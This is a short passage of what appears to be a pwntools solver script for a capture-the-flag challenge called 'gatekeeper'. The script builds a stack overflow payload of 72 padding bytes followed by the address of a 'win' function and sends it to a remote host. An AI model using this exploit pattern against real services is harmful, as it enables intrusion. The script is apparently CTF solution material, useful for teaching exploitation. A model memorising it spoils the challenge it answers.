@@ 30
OFFSET = 72


def main() -> None:
    elf = ELF(os.path.join(TASK, "public", "gatekeeper"))
    payload = b"A" * OFFSET + p64(elf.symbols["win"])

    io = remote(HOST, PORT)
    io.recvuntil(b":")
    io.sendline(payload)
    data = io.recvall(timeout=5)
